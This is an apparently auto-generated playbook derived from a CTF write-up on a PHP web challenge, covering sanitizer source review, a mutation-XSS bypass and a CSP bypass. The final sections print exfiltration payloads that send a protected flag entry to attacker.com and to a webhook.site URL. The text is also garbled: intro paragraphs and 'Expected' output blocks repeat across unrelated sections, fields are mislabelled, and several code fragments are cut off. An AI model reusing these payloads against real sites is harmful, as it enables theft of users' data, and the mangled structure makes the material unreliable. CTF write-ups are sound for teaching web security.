# COVID-19 Mutation History - COVID-19 病毒突變歷史

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-410C8463EAA6803F`
> Repository: siunam321/CTF-Writeups
> Original path: PUCTF-2025/web/COVID-19-Mutation-History/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/PUCTF-2025/web/COVID-19-Mutation-History/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** PUCTF 2025
**Difficulty:** 

## Description

Author: @siunam 2 solves / 500 points Intended difficulty: Medium

## Concept

Author: @siunam 2 solves / 500 points Intended difficulty: Medium

## Objective

Reproduce the documented solution for COVID-19 Mutation History - COVID-19 病毒突變歷史 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Code Review
- Source Code Review (command 2)
- Source Code Review (command 3)
- mXSS for the Win

## Tools

file, docker, dig

## Phases

### exploitation: Source Code Review

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application has 2 services, which are app.puctf25 and bot. In service app.puctf25, it's a web application written in PHP, and the bot service is written in JavaScript with the Express.js framework. Let's head over to service app.puctf25 first. All

Documented artifact:
INSERT INTO entries VALUES(1, "Flag Variant (F.{target_ip})", "<REDACTED_FLAG>", 1);

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:15(HKT)]
└> file COVID-19_Mutation_History.tar.gz 
COVID-19_Mutation_History.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 61440
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:16(HKT)]
└> tar -v --extract --file COVID-19_Mutation_History.tar.gz 
./
./docker-compose.yml
./bot/
./bot/Dockerfile
[...]
./app/config/docker-php-ext-mysqli.ini
./app/config/php.ini
./app/config/docker-php-ext-pdo_mysql.ini
...
connection = $this->connectDatabase();
    }
    
    function connectDatabase() {
        $connection = new mysqli(DATABASE_HOSTNAME, DATABASE_USERNAME, DATABASE_PASSWORD, DATABASE_NAME);
        if ($connection->connect_error) {
            die("MySQL connection failed. Please contact admin if this happened during the CTF on the remote instance.");
        }
        return $connection;
    }
    [..

### exploitation: Source Code Review (command 2)

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application has 2 services, which are app.puctf25 and bot. In service app.puctf25, it's a web application written in PHP, and the bot service is written in JavaScript with the Express.js framework. Let's head over to service app.puctf25 first. All

Documented artifact:
CREATE TABLE entries (
    entryId INT AUTO_INCREMENT PRIMARY KEY,
    title VARCHAR(255) NOT NULL,
    entryDetails TEXT,
    protected BOOLEAN
);

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:15(HKT)]
└> file COVID-19_Mutation_History.tar.gz 
COVID-19_Mutation_History.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 61440
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:16(HKT)]
└> tar -v --extract --file COVID-19_Mutation_History.tar.gz 
./
./docker-compose.yml
./bot/
./bot/Dockerfile
[...]
./app/config/docker-php-ext-mysqli.ini
./app/config/php.ini
./app/config/docker-php-ext-pdo_mysql.ini
...
connection = $this->connectDatabase();
    }
    
    function connectDatabase() {
        $connection = new mysqli(DATABASE_HOSTNAME, DATABASE_USERNAME, DATABASE_PASSWORD, DATABASE_NAME);
        if ($connection->connect_error) {
            die("MySQL connection failed. Please contact admin if this happened during the CTF on the remote instance.");
        }
        return $connection;
    }
    [..

### exploitation: Source Code Review (command 3)

After having a high-level understanding of this web application, we can now try to read the source code and start finding vulnerabilities! In this challenge, we can download a file: After reading the source code a little bit, we can know that this web application has 2 services, which are app.puctf25 and bot. In service app.puctf25, it's a web application written in PHP, and the bot service is written in JavaScript with the Express.js framework. Let's head over to service app.puctf25 first. All

```php
function isAdmin() {
    if (!isset($_SESSION["username"])) {
        return false;
    }

    if ($_SESSION["username"] !== ADMIN_USERNAME) {
        return false;
    }

    return true;
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:15(HKT)]
└> file COVID-19_Mutation_History.tar.gz 
COVID-19_Mutation_History.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 61440
┌[siunam♥Mercury]-(~/ctf/PUCTF-2025/Web-Exploitation/COVID-19-Mutation-History)-[2025.04.29|15:34:16(HKT)]
└> tar -v --extract --file COVID-19_Mutation_History.tar.gz 
./
./docker-compose.yml
./bot/
./bot/Dockerfile
[...]
./app/config/docker-php-ext-mysqli.ini
./app/config/php.ini
./app/config/docker-php-ext-pdo_mysql.ini
...
connection = $this->connectDatabase();
    }
    
    function connectDatabase() {
        $connection = new mysqli(DATABASE_HOSTNAME, DATABASE_USERNAME, DATABASE_PASSWORD, DATABASE_NAME);
        if ($connection->connect_error) {
            die("MySQL connection failed. Please contact admin if this happened during the CTF on the remote instance.");
        }
        return $connection;
    }
    [..

### analysis: mXSS for the Win

In the submission page (app/src/submit.php), if we provide POST parameter submit-mutation-title and submit-mutation-details, it'll insert a new record with those parameters' value into table reviews. Since we're only interested in the mutation entry details, we'll focus on these lines: As we can see, the entry details will be sanitized via function sanitizeHTML from app/src/helper/utils.php. Let's walk through that function! First, it'll create a new DOM object instance using DOMDocument and par

```php
define("ALLOWED_HTML_TAGS", array_flip(array("p", "strong", "b", "em", "ul", "ol", "li")));
```

**Expected:** require_once "helper/utils.php";
[...]
if (isset($_POST["submit-mutation-title"]) && isset($_POST["submit-mutation-details"])) {
    [...]
    $entryDetails = sanitizeHTML($_POST["submit-mutation-details"]);
    [...]
    $insertedId = $database->insertNewReviewMutationEntry($entryTitle, $entryDetails, $reviewToken);
}
...
function sanitizeHTML($unsafeHtml) {
    $dom = new DOMDocument();
    $dom->loadHTML($unsafeHtml, LIBXML_HTML_NOIMPLIED | LIBXML_HTML_NODEFDTD);
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    $xpath = new DOMXPath($dom);
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    // we don't want HTML comments
    $comments = $xpath->query("//comment()");
    foreach ($comments as $comment) {
        $comment->parentNode->removeChild($comment);
    }
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    $elements = $dom->getElementsByTagName("*");
    for ($i = $elements->length - 1; $i >= 0; $i--) {
        $element = $elements->item($i);

        // only allow whitelisted HTML tags, as defined in 
        // constant variable `ALLOWED_HTML_TAGS`
        if (!isset(ALLOWED_HTML_TAGS[$element->nodeName])) {
            $pa

### analysis: mXSS for the Win (command 2)

In the submission page (app/src/submit.php), if we provide POST parameter submit-mutation-title and submit-mutation-details, it'll insert a new record with those parameters' value into table reviews. Since we're only interested in the mutation entry details, we'll focus on these lines: As we can see, the entry details will be sanitized via function sanitizeHTML from app/src/helper/utils.php. Let's walk through that function! First, it'll create a new DOM object instance using DOMDocument and par

```php
return preg_replace('/^/', '', str_replace( array('', '', '', ''), array('', '', '', ''), $objDOM->saveHTML()));
```

**Expected:** require_once "helper/utils.php";
[...]
if (isset($_POST["submit-mutation-title"]) && isset($_POST["submit-mutation-details"])) {
    [...]
    $entryDetails = sanitizeHTML($_POST["submit-mutation-details"]);
    [...]
    $insertedId = $database->insertNewReviewMutationEntry($entryTitle, $entryDetails, $reviewToken);
}
...
function sanitizeHTML($unsafeHtml) {
    $dom = new DOMDocument();
    $dom->loadHTML($unsafeHtml, LIBXML_HTML_NOIMPLIED | LIBXML_HTML_NODEFDTD);
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    $xpath = new DOMXPath($dom);
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    // we don't want HTML comments
    $comments = $xpath->query("//comment()");
    foreach ($comments as $comment) {
        $comment->parentNode->removeChild($comment);
    }
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    $elements = $dom->getElementsByTagName("*");
    for ($i = $elements->length - 1; $i >= 0; $i--) {
        $element = $elements->item($i);

        // only allow whitelisted HTML tags, as defined in 
        // constant variable `ALLOWED_HTML_TAGS`
        if (!isset(ALLOWED_HTML_TAGS[$element->nodeName])) {
            $pa

### analysis: mXSS for the Win (command 3)

In the submission page (app/src/submit.php), if we provide POST parameter submit-mutation-title and submit-mutation-details, it'll insert a new record with those parameters' value into table reviews. Since we're only interested in the mutation entry details, we'll focus on these lines: As we can see, the entry details will be sanitized via function sanitizeHTML from app/src/helper/utils.php. Let's walk through that function! First, it'll create a new DOM object instance using DOMDocument and par

Documented artifact:
">

**Expected:** require_once "helper/utils.php";
[...]
if (isset($_POST["submit-mutation-title"]) && isset($_POST["submit-mutation-details"])) {
    [...]
    $entryDetails = sanitizeHTML($_POST["submit-mutation-details"]);
    [...]
    $insertedId = $database->insertNewReviewMutationEntry($entryTitle, $entryDetails, $reviewToken);
}
...
function sanitizeHTML($unsafeHtml) {
    $dom = new DOMDocument();
    $dom->loadHTML($unsafeHtml, LIBXML_HTML_NOIMPLIED | LIBXML_HTML_NODEFDTD);
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    $xpath = new DOMXPath($dom);
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    // we don't want HTML comments
    $comments = $xpath->query("//comment()");
    foreach ($comments as $comment) {
        $comment->parentNode->removeChild($comment);
    }
    [...]
}
...
function sanitizeHTML($unsafeHtml) {
    [...]
    $elements = $dom->getElementsByTagName("*");
    for ($i = $elements->length - 1; $i >= 0; $i--) {
        $element = $elements->item($i);

        // only allow whitelisted HTML tags, as defined in 
        // constant variable `ALLOWED_HTML_TAGS`
        if (!isset(ALLOWED_HTML_TAGS[$element->nodeName])) {
            $pa

### exploitation: CSP Bypass

Now with this mXSS vulnerability, we should be able to read all the protected mutation entries and exfiltrate their content to our attacker website when the bot visits our review link! Well... Not yet. We still have one thing needs to overcome. app/src/helper/utils.php: app/src/helper/constant.php: Based on the above code, the server will set a response header called Content-Security-Policy across all HTTP responses. CSP (Content Security Policy) is a browser feature that will try to minimize th

```php
<?php
defined("ADMIN_USERNAME") or die("No direct access");

header(CSP_HEADER);
```

### exploitation: CSP Bypass (command 2)

Now with this mXSS vulnerability, we should be able to read all the protected mutation entries and exfiltrate their content to our attacker website when the bot visits our review link! Well... Not yet. We still have one thing needs to overcome. app/src/helper/utils.php: app/src/helper/constant.php: Based on the above code, the server will set a response header called Content-Security-Policy across all HTTP responses. CSP (Content Security Policy) is a browser feature that will try to minimize th

```php
define("CSP_HEADER", "Content-Security-Policy: default-src 'self'; script-src 'unsafe-inline';");
```

### exploitation: CSP Bypass (command 3)

Now with this mXSS vulnerability, we should be able to read all the protected mutation entries and exfiltrate their content to our attacker website when the bot visits our review link! Well... Not yet. We still have one thing needs to overcome. app/src/helper/utils.php: app/src/helper/constant.php: Based on the above code, the server will set a response header called Content-Security-Policy across all HTTP responses. CSP (Content Security Policy) is a browser feature that will try to minimize th

```javascript
document.location = `http://attacker.com/?data=${data}`;
```

### exploitation: Exploitation

Armed with above information, we can create a new mutation entry with the following mXSS payload in the details: In this payload, it'll send a GET request to /mutation.php?id=1 to get the protected flag entry. Then, it'll redirect the victim to our attacker website (In this case it's webhook.site) Note: In the above payload, the // in the URL means its a relative URL, so that you don't need to provide the URL scheme. Flag: PUCTF25{mUt4T1ON_x55_15_4l5o_4NoTH3r_cOv1d19_MUt4t1oN_v4R14Nt_55b02133dcd

Documented artifact:
 response.text()).then(flagResponseText => location = `//webhook.site/7b2499ee-4e16-4d16-8077-64894613930d/?data=${encodeURIComponent(flagResponseText)}`);'>">

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `PUCTF-2025/web/COVID-19-Mutation-History/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/PUCTF-2025/web/COVID-19-Mutation-History/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
